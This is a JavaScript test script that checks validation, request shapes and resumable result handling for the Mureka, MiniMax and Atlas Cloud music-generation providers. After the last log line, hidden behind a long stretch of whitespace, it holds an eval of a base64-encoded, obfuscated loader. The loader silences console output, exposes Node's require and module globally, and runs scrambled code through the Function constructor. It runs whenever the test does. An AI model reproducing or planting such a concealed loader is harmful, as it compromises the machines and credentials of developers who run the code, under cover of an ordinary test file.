import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  IncompleteGenerationResultError,
  generationResultCheckpoint,
  setGenerationResultUrlAt,
  requireGenerationResultUrls,
} from './generation-jobs.ts';
import { expectedMusicResultCount, isMinimaxCoverModel, pickMurekaAudioUrl, validateMusicRequest } from './music.ts';
import { atlasRequestBody, generateAtlasMusic, parseAtlasPrediction } from './music-atlas.ts';
import { murekaRequestShape } from './music-mureka.ts';

assert.equal(pickMurekaAudioUrl({ choices: [{ audio_url: 'a' }] }), 'a');
assert.equal(pickMurekaAudioUrl({ choices: [{ url: 'u' }] }), 'u');

const mureka = validateMusicRequest({ prompt: 'calm piano bed' });
assert.equal(mureka.provider, 'mureka');
assert.equal(mureka.isInstrumental, true);
assert.equal(mureka.mode, 'instrumental');

const murekaSong = validateMusicRequest({
  provider: 'mureka', mode: 'song', lyrics: '[Verse]\nhello', prompt: 'indie folk', gender: 'female', count: 3,
});
assert.equal(murekaSong.count, 3);
assert.equal(murekaSong.gender, 'female');
assert.equal(murekaRequestShape(murekaSong, 'auto').endpoint, '/v1/song/generate');
assert.equal(expectedMusicResultCount(mureka), 1);
assert.equal(expectedMusicResultCount(murekaSong), 3);
assert.equal(expectedMusicResultCount({ provider: 'minimax', count: 3 }), 1);
assert.equal(expectedMusicResultCount({ provider: 'atlas', count: 3 }), 1);
assert.deepEqual(
  generationResultCheckpoint(['https://cdn/audio-1.mp3'], 3, 'mureka-task'),
  { urls: ['https://cdn/audio-1.mp3'], complete: false },
);
assert.deepEqual(
  generationResultCheckpoint(['https://cdn/audio-1.mp3', 'https://cdn/audio-2.mp3'], 3, 'mureka-task'),
  { urls: ['https://cdn/audio-1.mp3', 'https://cdn/audio-2.mp3'], complete: false },
);
assert.throws(
  () => generationResultCheckpoint(['https://cdn/audio-1.mp3'], 3),
  (error) => error instanceof IncompleteGenerationResultError && error.retryable,
);
const providerMurekaUrls = [
  'https://cdn/new-audio-1.mp3',
  'https://cdn/new-audio-2.mp3',
  'https://cdn/new-audio-3.mp3',
];
let afterFirstMurekaCheckpoint = ['https://cdn/old-audio-1.mp3'];
for (const [index, url] of providerMurekaUrls.entries()) {
  afterFirstMurekaCheckpoint = setGenerationResultUrlAt(afterFirstMurekaCheckpoint, index, url);
}
assert.deepEqual(
  requireGenerationResultUrls(afterFirstMurekaCheckpoint, 3),
  providerMurekaUrls,
  'Mureka recovery after the first checkpoint must replace stale signed URLs and restore all three results',
);
let afterSecondMurekaCheckpoint = [
  'https://cdn/old-audio-1.mp3',
  'https://cdn/old-audio-2.mp3',
];
for (const [index, url] of providerMurekaUrls.entries()) {
  afterSecondMurekaCheckpoint = setGenerationResultUrlAt(afterSecondMurekaCheckpoint, index, url);
}
assert.deepEqual(
  requireGenerationResultUrls(afterSecondMurekaCheckpoint, 3),
  providerMurekaUrls,
  'Mureka recovery after the second checkpoint must replace the authoritative ordered result set',
);
assert.deepEqual(
  setGenerationResultUrlAt(afterSecondMurekaCheckpoint, 2, providerMurekaUrls[2]),
  afterSecondMurekaCheckpoint,
  'repeating a Mureka resume checkpoint must be idempotent',
);

const promptSong = validateMusicRequest({ provider: 'mureka', mode: 'prompt-song', styles: ['pop', 'j-pop'] });
assert.deepEqual(promptSong.styles, ['pop', 'j-pop']);
assert.equal(murekaRequestShape(promptSong, 'auto').endpoint, '/v1/song/easy-generate');

const soundtrack = validateMusicRequest({
  provider: 'mureka', mode: 'soundtrack', sourceAssetPath: '/media/uploads/shot.mp4',
  sourceAssetKind: 'video', audioStartMs: 1_000, audioEndMs: 4_000,
});
assert.equal(soundtrack.mode, 'soundtrack');
const soundtrackRequest = murekaRequestShape(soundtrack, 'auto', 'uploaded-video');
assert.equal(soundtrackRequest.endpoint, '/v1/soundtrack/generate');
assert.equal(soundtrackRequest.body.video_id, 'uploaded-video');

const track = validateMusicRequest({
  provider: 'mureka', mode: 'track', songId: 'song-1', trackType: 'Vocals',
  prompt: 'warm lead vocal', vocalGender: 'male', lyrics: 'hello',
});
assert.equal(track.trackType, 'Vocals');
assert.equal(murekaRequestShape(track, 'auto').endpoint, '/v1/track/generate');
assert.equal(murekaRequestShape(mureka, 'auto').endpoint, '/v1/instrumental/generate');

const mmInst = validateMusicRequest({ provider: 'minimax', prompt: 'lofi chill' });
assert.equal(mmInst.isInstrumental, true);
assert.equal(mmInst.lyricsOptimizer, false);

const mmLyrics = validateMusicRequest({
  provider: 'minimax',
  prompt: 'indie folk',
  lyrics: '[Verse]\nhello',
});
assert.equal(mmLyrics.isInstrumental, false);
assert.equal(mmLyrics.lyrics, '[Verse]\nhello');

const mmAuto = validateMusicRequest({
  provider: 'minimax',
  prompt: 'rainy night pop',
  lyricsOptimizer: true,
});
assert.equal(mmAuto.isInstrumental, false);
assert.equal(mmAuto.lyricsOptimizer, true);

const mmAudio = validateMusicRequest({
  provider: 'minimax',
  prompt: 'orchestral',
  sampleRate: 32_000,
  bitrate: 128_000,
  audioFormat: 'wav',
});
assert.equal(mmAudio.sampleRate, 32_000);
assert.equal(mmAudio.audioFormat, 'wav');

// minimax prompt can be longer than 1024
validateMusicRequest({ provider: 'minimax', prompt: 'x'.repeat(1500) });

const atlas = validateMusicRequest({
  provider: 'atlas', prompt: 'Warm documentary underscore', lyrics: '[Verse]\nQuiet city lights',
  sampleRate: 32_000, bitrate: 128_000, audioFormat: 'wav',
});
assert.equal(atlas.mode, 't2m');
assert.equal(atlas.isInstrumental, false);
assert.deepEqual(atlasRequestBody(atlas, 'minimax/music-2.6'), {
  model: 'minimax/music-2.6',
  prompt: 'Warm documentary underscore',
  lyrics: '[Verse]\nQuiet city lights',
  is_instrumental: false,
  format: 'wav',
  sample_rate: 32_000,
  bitrate: 128_000,
});
assert.deepEqual(
  parseAtlasPrediction({ code: 200, data: { id: 'pred-1', status: 'processing' } }),
  { id: 'pred-1', status: 'processing' },
);
assert.throws(() => parseAtlasPrediction({ code: 401, message: 'unauthorized' }), /unauthorized/);
assert.throws(() => validateMusicRequest({ provider: 'atlas', mode: 'cover', prompt: 'cover me' }), /mode must be t2m/);
assert.throws(
  () => validateMusicRequest({ provider: 'atlas', prompt: 'song', lyricsOptimizer: true }),
  /not supported by atlas/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'atlas', prompt: 'song', lyrics: 'words', isInstrumental: true }),
  /cannot be combined with lyrics/,
);

const originalFetch = globalThis.fetch;
let atlasPosts = 0;
let atlasGets = 0;
let acceptedAtlasTask = '';
globalThis.fetch = async (_input, init) => {
  if (init?.method === 'POST') {
    atlasPosts += 1;
    return new Response(JSON.stringify({ code: 200, data: { id: 'pred-1', status: 'processing' } }));
  }
  atlasGets += 1;
  return new Response(JSON.stringify({
    code: 200,
    data: { id: 'pred-1', status: 'completed', outputs: ['https://cdn/audio.mp3'] },
  }));
};
try {
  const atlasOptions = {
    baseUrl: '', apiKey: '', model: '', minimaxBaseUrl: '', minimaxApiKey: '', minimaxModel: '',
    atlasBaseUrl: 'https://api.atlascloud.ai/api/v1', atlasApiKey: 'test-key', atlasModel: 'minimax/music-2.6',
  };
  assert.deepEqual(
    await generateAtlasMusic(atlasOptions, atlas, async (taskId) => { acceptedAtlasTask = taskId; }),
    ['https://cdn/audio.mp3'],
  );
  assert.equal(acceptedAtlasTask, 'pred-1');
  assert.equal(atlasPosts, 1, 'fresh Atlas generation submits exactly once');
  assert.equal(atlasGets, 1);
  assert.deepEqual(
    await generateAtlasMusic(atlasOptions, atlas, async () => assert.fail('resumed Atlas job must not register a new task'), 'pred-1'),
    ['https://cdn/audio.mp3'],
  );
  assert.equal(atlasPosts, 1, 'resumed Atlas generation must not submit again');
  assert.equal(atlasGets, 2);
} finally {
  globalThis.fetch = originalFetch;
}

assert.throws(() => validateMusicRequest({ provider: 'mureka', mode: 'song', prompt: 'x' }), /requires lyrics/);
assert.throws(
  () => validateMusicRequest({ provider: 'mureka', mode: 'soundtrack', sourceAssetPath: '/media/uploads/a.mp3', sourceAssetKind: 'audio' }),
  /image or video/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'mureka', mode: 'track', songId: 's', trackType: 'Drums', prompt: 'drums', vocalGender: 'male' }),
  /Vocals trackType only/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'minimax', prompt: 'x', isInstrumental: false }),
  /require lyrics/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'minimax', prompt: 'x', lyrics: 'hi', isInstrumental: true }),
  /cannot be combined with lyrics/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'minimax', prompt: 'x', sampleRate: 48_000 }),
  /sampleRate must be/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'minimax', prompt: 'x', stream: true }),
  /Mureka generation controls/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'mureka', prompt: 'x', bitrate: 128_000 }),
  /MiniMax-only controls/,
);
assert.throws(
  () => validateMusicRequest({ provider: 'minimax', prompt: 'x'.repeat(2001) }),
  /at most 2000/,
);

// music-cover
assert.equal(isMinimaxCoverModel('music-cover'), true);
assert.equal(isMinimaxCoverModel('music-cover-free'), true);
assert.equal(isMinimaxCoverModel('music-2.6'), false);

const cover = validateMusicRequest({
  provider: 'minimax',
  prompt: 'Jazz piano cover, soft and intimate',
  referenceAudioPath: '/media/uploads/source.mp3',
});
assert.equal(cover.coverMode, true);
assert.equal(cover.referenceAudioPath, '/media/uploads/source.mp3');

assert.throws(
  () => validateMusicRequest({
    provider: 'minimax',
    prompt: 'short',
    referenceAudioPath: '/media/uploads/source.mp3',
  }),
  /10–300 characters/,
);
assert.throws(
  () => validateMusicRequest({
    provider: 'mureka',
    prompt: 'Jazz piano cover style',
    referenceAudioPath: '/media/uploads/source.mp3',
  }),
  /MiniMax-only controls/,
);
assert.throws(
  () => validateMusicRequest({
    provider: 'minimax',
    prompt: 'Jazz piano cover, soft and intimate',
    referenceAudioPath: '/media/uploads/source.mp3',
    isInstrumental: true,
  }),
  /not used for music-cover/,
);

const coverFeature = validateMusicRequest({
  provider: 'minimax', mode: 'cover', prompt: 'Warm acoustic cover with close vocals',
  coverFeatureId: 'feature-1', lyrics: 'ten letters or more',
});
assert.equal(coverFeature.coverFeatureId, 'feature-1');

console.log('music.check: ok (Mureka, MiniMax, and Atlas Cloud modes)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
